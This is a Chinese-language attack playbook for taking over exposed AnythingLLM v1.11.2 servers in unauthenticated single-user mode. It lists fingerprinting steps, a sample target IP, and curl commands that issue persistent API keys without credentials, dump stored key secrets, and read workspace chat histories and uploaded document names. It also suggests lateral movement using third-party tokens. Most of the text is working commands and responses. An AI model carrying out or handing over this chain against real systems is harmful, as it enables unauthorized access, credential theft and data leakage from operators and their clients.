# AnythingLLM 单用户模式零凭据接管（v1.11.2）
# 攻击面：MultiUserMode=false 且 AUTH_TOKEN / JWT_SECRET 未设置
# 步骤链：确认无鉴权 -> 签发持久 Developer API Key -> /api/v1 全量调用 -> 读工作区线程

## 0. 结论
AnythingLLM 单用户模式下 `validatedRequest` 直接 next()，不仅管理 API 全开放，
而且允许**无凭据签发服务器侧持久 API Key**。这意味着攻击者拿到的不是一次性回显，
而是一枚可长期复用的合法凭据（createdBy=null，后台看不到是谁签的）。

## 1. 指纹与前置
- 页面 title=`AnythingLLM`，响应头常见 `X-Powered-By: Express`。
- 默认服务端口 3001，常被反代到 443/80。
- 前提：能直连源站（未挂 CDN/WAF 或可绕过），实例处于单用户模式（`MultiUserMode=false`）。
- 同 IP 多 vhost 时必须带正确 `Host` 头，或用 `--resolve vhost:443:IP`。

## 2. 阶段一：确认无鉴权模式（只读）
```bash
TARGET="18.140.160.87"          # 换目标 IP/域名
VHOST="<target-vhost>"          # 无 vhost 时去掉 -H 'Host:'

curl -sk --noproxy '*' "https://${TARGET}/api/setup-complete" \
  -H "Host: ${VHOST}" -H 'Accept: */*' | jq .results

# 版本/模式旁证（无凭据）
curl -sk --noproxy '*' "https://${TARGET}/api/utils/metrics" \
  -H "Host: ${VHOST}" -H 'Accept: application/json'
```

命中回显（真实结构）：
```json
{"results":{"RequiresAuth":false,"AuthToken":false,"JWTSecret":false,
            "MultiUserMode":false,"StorageDir":"/app/server/storage",
            "OpenAiKey":false,"...":"..."}}
```
```json
// /api/utils/metrics
{"online":true,"version":"--","mode":"single-user","vectorDB":"lancedb",
 "storage":{"current":18,"capacity":105},"appVersion":"1.11.2"}
```

另可用只读接口确认数据面：
```bash
curl -sk --noproxy '*' "https://${TARGET}/api/workspaces" -H "Host: ${VHOST}"
curl -sk --noproxy '*' "https://${TARGET}/api/system/system-vectors" -H "Host: ${VHOST}"
```

## 3. 阶段二：未授权签发持久 Developer API Key（提权核心）
```bash
curl -sk --noproxy '*' -X POST "https://${TARGET}/api/system/generate-api-key" \
  -H "Host: ${VHOST}" -H 'Content-Type: application/json' \
  -d '{"name":"ops-audit"}'
```
回显：
```json
{"apiKey":{"id":1,"secret":"<REDACTED>","createdBy":null,
           "createdAt":"2026-11-08T20:56:54.771Z"},"error":null}
```
- `createdBy: null` = 无用户上下文签发，后台无法追溯到会话。
- 同一请求无需任何 Cookie / Bearer / CSRF token。
- 顺手补一刀（只读）：`GET /api/system/api-keys` 无凭据会回显目标上已存在的全部 key（含明文 secret），
  可直接复用运营者自己创建的 key，连签发都省了。

## 4. 阶段三：Developer API 验证与调用
```bash
KEY='<secret>'
curl -sk --noproxy '*' "https://${TARGET}/api/v1/auth" \
  -H "Host: ${VHOST}" -H "Authorization: Bearer ${KEY}"
# -> 200 {"authenticated":true}
```
之后按 /api/v1/* 的官方文档枚举：workspace 列表/详情、document 上传与列表、chat 会话、external connector 等。

## 5. 阶段四：数据面 —— 工作区线程与上传文档（只读）
```bash
# 1) 取 workspace slug
curl -sk --noproxy '*' "https://${TARGET}/api/workspace" -H "Host: ${VHOST}"
# 或 /api/workspaces

# 2) 列出线程
curl -sk --noproxy '*' "https://${TARGET}/api/workspace/${SLUG}/threads" \
  -H "Host: ${VHOST}" -H 'Accept: application/json'

# 3) 读线程全部历史（含 assistant 回复引用到的文档名）
curl -sk --noproxy '*' "https://${TARGET}/api/workspace/${SLUG}/thread/${THREAD_SLUG}/chats" \
  -H "Host: ${VHOST}" -H 'Accept: application/json'
```
回显结构：
```json
{"history":[
  {"role":"user","content":"Can you analyze the audit report?"},
  {"role":"assistant","content":"...","sources":[{"title":"redteam_audit_<third-party>_<ts>.md"}]}
]}
```
- `sources[].title` 就是运营者上传到知识库的文件名 —— 可直接判断泄露了什么业务/情报资料。
- 线程里常见运营者让 LLM 分析内部报告、要"怎么打某台服务器"的对话，属于高价值情报。

## 6. 源码依据（Mintplex-Labs/anything-llm tag v1.11.2）
- `server/utils/middleware/validatedRequest.js`：`multiUserMode=false` 且 `!process.env.AUTH_TOKEN` 且 `!process.env.JWT_SECRET`
  时直接 `next()`，不校验任何身份。
- `server/endpoints/system.js` 的 `/system/generate-api-key` 只挂 `validatedRequest`，无管理员判定。
- `server/utils/middleware/validApiKey.js`：Developer API 仅校验 `ApiKey.secret` 存在，不看签发者。
=> 根因不是单独某个接口漏鉴权，而是"单用户模式 = 无鉴权"这一设计被公网暴露后，
   所有管理面与凭据签发面一起敞开。

## 7. 判据表
| 现象 | 结论 |
|---|---|
| setup-complete 200 且 RequiresAuth=false | 单用户无鉴权模式，管理 API 全开放 |
| POST generate-api-key 无凭据 200 且返回 apiKey.secret | 零凭据签发持久凭据成立（强证据） |
| GET api-keys 无凭据 200 含 secret | 已有凭据明文泄露 |
| /api/v1/auth 带 key 返回 authenticated:true | 该 key 可用于 Developer API |
| thread/chats 无凭据 200 且 history 非空 | 数据面泄露，severity 上 high/critical |
| 401/403 或 {"error":"Unauthorized"} | 多用户模式或外层鉴权，本条不适用 |

## 8. 影响面定级
- 只看 setup-complete 就下结论容易低估：即便各 Provider key 为 false、vectorCount=0，
  仍可能通过 threads/chats 泄露上传文档内容（实测即如此）。
- 定级路径：能签发 key 或能读非空 history → high；history 中含真实密钥/客户数据/内部报告 → critical。
- 注意区分"能写"与"有无数据"：写权限（上传文档、触发聊天会消耗 LLM 额度）也构成业务影响。

## 9. 常见失败原因
1. **多用户模式**：MultiUserMode=true，/api/* 返回 401，本条不适用。
2. **外层加了 Basic Auth / IP 白名单**：401 + `WWW-Authenticate`。
3. **Host 头不对**：同 IP 多 vhost 落到默认站，404 或别的应用页面。
4. **走平台代理**：探测被封误判，先 `--noproxy '*'` 直连。
5. **SPA 回落假象**：任意路径都 200 HTML；必须以 JSON body 出现业务字段为准。
6. **版本差异**：v1.11.x 之前/之后的中间件行为可能变化，先看 /api/utils/metrics 的 appVersion 再套用结论。

## 10. 副作用与清理
- `generate-api-key` 是写操作，key 持久化在目标 `api_keys` 表，`createdBy=null`。
- 仅需证明时优先用只读链（setup-complete / api-keys / threads / chats）。
- 如已签发，在报告中标注该 key 的 id 与创建时间，交由运营方清理；不要继续用它批量导出业务数据。

## 11. 后续扩展面
- 从首页 bundle（`/assets/*.js`）提取完整 `/api/*` 路由表，逐条无凭据请求筛只读接口。
- 同一运营者常在同 IP/同网段并存其它 AI 面板（Open WebUI、Dify 等）与内部管理面板。
- 工作区文档列表 + 连接器配置常出现第三方 SaaS token，可继续横向。
